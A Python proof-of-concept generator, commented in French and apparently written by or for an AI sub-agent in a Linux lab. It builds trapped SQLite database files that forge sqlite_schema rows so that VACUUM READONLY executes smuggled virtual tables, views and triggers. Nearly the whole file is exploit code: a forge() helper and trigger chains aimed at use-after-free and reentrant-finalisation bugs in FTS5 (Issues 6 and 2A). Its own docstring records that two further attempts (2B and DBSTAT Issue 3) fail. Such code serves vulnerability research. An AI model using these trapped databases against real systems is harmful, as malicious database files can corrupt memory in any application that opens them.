#!/usr/bin/env python3
"""mktrap.py - fabrique les bases piegees « VACUUM READONLY » du sous-agent
vac-issues26 (Issues 2A/2B et 6 du second rapport SQLite du 01/12/2026, plus
une tentative Issue 3 DBSTAT).

Principe (repris de agents/vac-prims-1102/tools/mktrap.py) : des lignes forgees
de main.sqlite_schema sont executees par execSql() de sqlite3RunVacuum() dans
vacuum_db (db->init.iDb = nDb) :
- type='table' (rootpage>0) : etape 1 -> CREATE TABLE / CREATE VIRTUAL TABLE
  dans vacuum_db (les vtabs FTS5 y creent leurs tables d'ombre) ;
- type='index' (rootpage 0) : etape 2 -> CREATE VIEW / CREATE TRIGGER executes
  dans vacuum_db. Astuce nouvelle : une ligne type='index' dont le SQL est
  CREATE VIEW cree la vue dans vacuum_db a l'etape 2 (le chargement du schema
  de main la refuse : « malformed database schema », mais le VACUUM READONLY
  passe par la lecture directe de main.sqlite_schema et l'execute quand meme) ;
- etape 3 : pour chaque table reelle de main (copiee avant les tables d'ombre
  des vtabs), `INSERT INTO vacuum_db.x SELECT * FROM main.x` tire les triggers
  de vacuum_db.

Issue 6 (fts5StructureMakeWritable, niveau vide) : trigger tr_pre (sur `pre`,
1 ligne) qui remplit td1 (vtab FTS5 creee a l'etape 1) + config ; trigger
tr_t1 (sur `t1`, 1 ligne) qui fait `INSERT OR IGNORE INTO sk SELECT term FROM
vc LIMIT 4` (vc = fts5vocab de vacuum_db sur td1) ; trigger tr_sk (sur `sk`)
qui insere dans td1 pendant le parcours du curseur fts5vocab -> structure
partagee (nRef>1) avec un niveau vide -> MakeWritable echoue sans erreur ->
realloc de la structure partagee pendant que le curseur la tient -> UAF.

Issue 2A (finalisation reentrante FTS5) : vtab ft (content='t_src') creee a
l'etape 1 ; vues blob/text/t_src creees a l'etape 2 (lignes type='index') ;
trigger tr_pre qui insere dans ft ; trigger tr_t1 qui fait
`DELETE FROM ft WHERE ft MATCH 'hello'` -> le SELECT de contenu (vue t_src)
appelle rtreecheck. rtreecheck(<table>) force zDb="main" ; on passe donc le
nom du schema vacuum_db (aleatoire) par
`(SELECT name FROM pragma_database_list WHERE name LIKE 'vacuum_%')`
(forme a 2 arguments rtreecheck(zDb, table)) -> les vues text_*/blob_* de
vacuum_db sont utilisees -> requete sur ft -> la declaration en cache
FTS5_STMT_LOOKUP est finalisee pendant que le DELETE la tient.

Issue 2B (vue de contenu avec sous-requetes sur ft) : tente aussi ; echoue
des la preparation en VACUUM (« recursively defined fts5 content table ») car
le cache FTS5_STMT_LOOKUP est prepare sous bLock (fts5StorageGetStmt).

Issue 3 (DBSTAT apres DETACH) : tentative de controle avec un vtab dbstat
cree dans vacuum_db ; le DETACH necessaire au bug est impossible dans le SQL
smuggled (CREATE seulement) -> pas d'UAF.

Usage : mktrap.py <outdir> <cli>
Aucun test iPhone (directive d367d03) : labo Linux x86_64 seulement.
"""
import os
import stat
import subprocess
import sys

HDR = """.bail off
.open '{db}'
.dbconfig defensive off
"""

PAD = ("CREATE TABLE pad(x);\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n"
       "INSERT INTO pad VALUES(zeroblob(1500));\n")

# Nom dynamique du schema attache par sqlite3RunVacuum (« vacuum_%016llx »).
VDYN = "(SELECT name FROM pragma_database_list WHERE name LIKE 'vacuum_%')"


def forge(type_, name, tbl, root, sql):
    return ("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
            "'%s','%s','%s',%d,'%s');\n" % (type_, name, tbl, root, sql.replace("'", "''")))


# --------------------------------------------------------------------------- #
# Issue 6 : fts5StructureMakeWritable (niveau vide)
# --------------------------------------------------------------------------- #
I6_SETUP = [
    "INSERT INTO td1(rowid,a,u_meta) VALUES(91,fts5_locale('en_US',"
    "'dependent element historic controllable controlling rollinstall waterfall'),'m0')",
    "INSERT INTO td1(td1, rank) VALUES('pgsz', 32), ('secure-delete', 1), ('crisismerge', 2)",
    "INSERT INTO td1(td1, rank) VALUES('hashsize', 128),('usermerge', 4),"
    "('deletemerge', 10),('secure-delete', 1),('insttoken', 1),('automerge', 0)",
    "INSERT INTO td1(rowid, a, b) VALUES(512, 'alpha beta', 'gamma'), "
    "(1, 'alpha delta', 'epsilon'), (3, 'alpha zeta', 'eta')",
    "INSERT INTO td1(a) VALUES('00_dup aa bb')",
    "INSERT INTO td1(a) VALUES('00_dup bb cc')",
    "INSERT INTO td1(a) VALUES('00_dup cc dd')",
]


def issue6(name="i6_vac", with_sk_trigger=True):
    td1 = ("CREATE VIRTUAL TABLE IF NOT EXISTS td1 USING fts5(a, b, "
           "tokendata=1, detail=none, prefix='2', u_meta UNINDEXED, locale=1)")
    vc = "CREATE VIRTUAL TABLE IF NOT EXISTS vc USING fts5vocab(td1, col)"
    tr_pre = ("CREATE TRIGGER tr_pre AFTER INSERT ON pre BEGIN "
              + "; ".join(I6_SETUP) + "; END")
    tr_t1 = ("CREATE TRIGGER tr_t1 AFTER INSERT ON t1 BEGIN "
             "INSERT OR IGNORE INTO sk(t) SELECT term FROM vc LIMIT 4; END")
    tr_sk = ("CREATE TRIGGER tr_sk AFTER INSERT ON sk BEGIN "
             "INSERT INTO td1(a) VALUES('00_mut zz'); END")
    body = ("CREATE TABLE pre(x);\nINSERT INTO pre VALUES(1);\n"
            "CREATE TABLE sk(t TEXT);\n"
            "CREATE TABLE t1(a);\nINSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "td1", "td1", 2, td1)
            + forge("table", "vc", "vc", 2, vc)
            + forge("index", "tr_pre", "pre", 0, tr_pre)
            + forge("index", "tr_t1", "t1", 0, tr_t1))
    if with_sk_trigger:
        body += forge("index", "tr_sk", "sk", 0, tr_sk)
    body += "PRAGMA writable_schema=RESET;\n"
    return name, body


# --------------------------------------------------------------------------- #
# Issue 2A : finalisation reentrante FTS5 (content= vue + rtreecheck)
# --------------------------------------------------------------------------- #
def issue2a(name="i2a_vac", trigger=True, view_content=True):
    ft = ("CREATE VIRTUAL TABLE IF NOT EXISTS ft USING fts5(a, "
          "content='t_src', content_rowid='id')")
    views = [
        ("blob_rowid", "CREATE VIEW blob_rowid AS SELECT 1 AS rowid, 1 AS nodeno"),
        ("blob_parent", "CREATE VIEW blob_parent AS SELECT 1 AS nodeno, 1 AS parentnode WHERE 0"),
        ("blob_node", "CREATE VIEW blob_node AS SELECT 1 AS nodeno, "
                      "substr(X'0000000100000000000000010000000000000000',1, "
                      "20 + length(b.a)*0) AS data FROM ft b WHERE b.rowid = 2"),
        ("blob", "CREATE VIEW blob AS SELECT 1 AS id, 0.0 AS x1, 0.0 AS x2"),
        ("text_rowid", "CREATE VIEW text_rowid AS SELECT 1 AS rowid, 1 AS nodeno"),
        ("text_parent", "CREATE VIEW text_parent AS SELECT 1 AS nodeno, 1 AS parentnode WHERE 0"),
        ("text_node", "CREATE VIEW text_node AS SELECT 1 AS nodeno, "
                      "substr(X'0000000100000000000000010000000000000000',1, "
                      "20 + length(rtreecheck(" + VDYN + ", "
                      "typeof(zeroblob(length(a.a)))))*0) AS data "
                      "FROM ft a WHERE a.rowid = 2"),
        ("text", "CREATE VIEW text AS SELECT 1 AS id, 0.0 AS x1, 0.0 AS x2"),
    ]
    if view_content:
        views.append(("t_src", "CREATE VIEW t_src AS SELECT id, CASE WHEN id = 1 "
                               "THEN rtreecheck(" + VDYN + ", 'text') ELSE 'world' END AS a "
                               "FROM t_rows"))
    else:
        views.append(("t_src", "CREATE VIEW t_src AS SELECT id, 'world' AS a FROM t_rows"))
    tr_pre = ("CREATE TRIGGER tr_pre AFTER INSERT ON pre BEGIN "
              "INSERT INTO ft(rowid, a) VALUES(1, 'hello'), (2, 'world'); "
              "DELETE FROM ft WHERE rowid = 999; END")
    tr_t1 = ("CREATE TRIGGER tr_t1 AFTER INSERT ON t1 BEGIN "
             "DELETE FROM ft WHERE ft MATCH 'hello'; END")
    body = ("CREATE TABLE t_rows(id INT, v ANY);\n"
            "INSERT INTO t_rows VALUES(1, 'a'), (2, 1);\n"
            "CREATE TABLE pre(x);\nINSERT INTO pre VALUES(1);\n"
            "CREATE TABLE t1(a);\nINSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "ft", "ft", 2, ft))
    for vn, vsql in views:
        body += forge("index", vn, vn, 0, vsql)
    body += forge("index", "tr_pre", "pre", 0, tr_pre)
    if trigger:
        body += forge("index", "tr_t1", "t1", 0, tr_t1)
    body += "PRAGMA writable_schema=RESET;\n"
    return name, body


# --------------------------------------------------------------------------- #
# Issue 2B : vue de contenu avec sous-requetes sur ft (tentative)
# --------------------------------------------------------------------------- #
def issue2b(name="i2b_vac"):
    ft = ("CREATE VIRTUAL TABLE IF NOT EXISTS ft USING fts5(a, "
          "content='t_src', content_rowid='id')")
    tsrc = ("CREATE VIEW t_src AS SELECT id, CASE WHEN id=1 THEN "
            "(SELECT a.a || (SELECT b.a FROM ft b WHERE b.rowid=2) "
            "FROM ft a WHERE a.rowid=2) ELSE 'world' END AS a FROM t_rows")
    tr_pre = ("CREATE TRIGGER tr_pre AFTER INSERT ON pre BEGIN "
              "INSERT INTO ft(rowid, a) VALUES(1, 'hello'), (2, 'world'); "
              "DELETE FROM ft WHERE rowid = 999; END")
    body = ("CREATE TABLE t_rows(id INT);\nINSERT INTO t_rows VALUES(1), (2);\n"
            "CREATE TABLE pre(x);\nINSERT INTO pre VALUES(1);\n"
            "CREATE TABLE t1(a);\nINSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "ft", "ft", 2, ft)
            + forge("index", "t_src", "t_src", 0, tsrc)
            + forge("index", "tr_pre", "pre", 0, tr_pre)
            + forge("index", "tr_t1", "t1", 0,
                    "CREATE TRIGGER tr_t1 AFTER INSERT ON t1 BEGIN "
                    "DELETE FROM ft WHERE ft MATCH 'hello'; END")
            + "PRAGMA writable_schema=RESET;\n")
    return name, body


# --------------------------------------------------------------------------- #
# Issue 3 : DBSTAT dans vacuum_db (controles d'atteignabilite)
# --------------------------------------------------------------------------- #
def issue3(name="i3_pwn"):
    """dbstat('main') force dans vacuum_db puis requete par CREATE TABLE AS
    SELECT (le SQL de l'etape 1 n'est pas dans un trigger : DIRECTONLY OK)."""
    dd = "CREATE VIRTUAL TABLE IF NOT EXISTS dd USING dbstat('main')"
    sel = "CREATE TABLE IF NOT EXISTS pwn AS SELECT count(*) AS n FROM dd"
    body = ("CREATE VIEW pwn AS SELECT NULL AS n;\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "dd", "dd", 2, dd)
            + forge("table", "pwn", "pwn", 2, sel)
            + "PRAGMA writable_schema=RESET;\n")
    return name, body


def issue3_trig(name="i3_trig"):
    """dbstat('main') utilise dans un trigger : refuse (DIRECTONLY)."""
    dd = "CREATE VIRTUAL TABLE IF NOT EXISTS dd USING dbstat('main')"
    tr_t1 = ("CREATE TRIGGER tr_t1 AFTER INSERT ON t1 BEGIN "
             "INSERT INTO sk SELECT count(*) FROM dd; END")
    body = ("CREATE TABLE sk(t TEXT);\n"
            "CREATE TABLE t1(a);\nINSERT INTO t1 VALUES(42);\n"
            "PRAGMA writable_schema=ON;\n"
            + forge("table", "dd", "dd", 2, dd)
            + forge("index", "tr_t1", "t1", 0, tr_t1)
            + "PRAGMA writable_schema=RESET;\n")
    return name, body


CASES = [issue6, issue2a, issue2b, issue3, issue3_trig]


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    cli = sys.argv[2]
    os.makedirs(out, exist_ok=True)
    names = []
    for fn in CASES:
        name, body = fn()
        db = os.path.abspath(os.path.join(out, name + ".db"))
        scr = HDR.format(db=db) + PAD + body
        p = os.path.join(out, name + ".sql")
        with open(p, "w", encoding="utf-8") as f:
            f.write(scr)
        if os.path.exists(db):
            os.remove(db)
        r = subprocess.run([cli, p], text=True, capture_output=True, timeout=120)
        err = (r.stderr or "").strip().replace("\n", " ")[:200]
        print("%-12s rc=%-3d %s" % (name, r.returncode, err))
        names.append(name)
    print("traps:", " ".join(names))


if __name__ == "__main__":
    main()
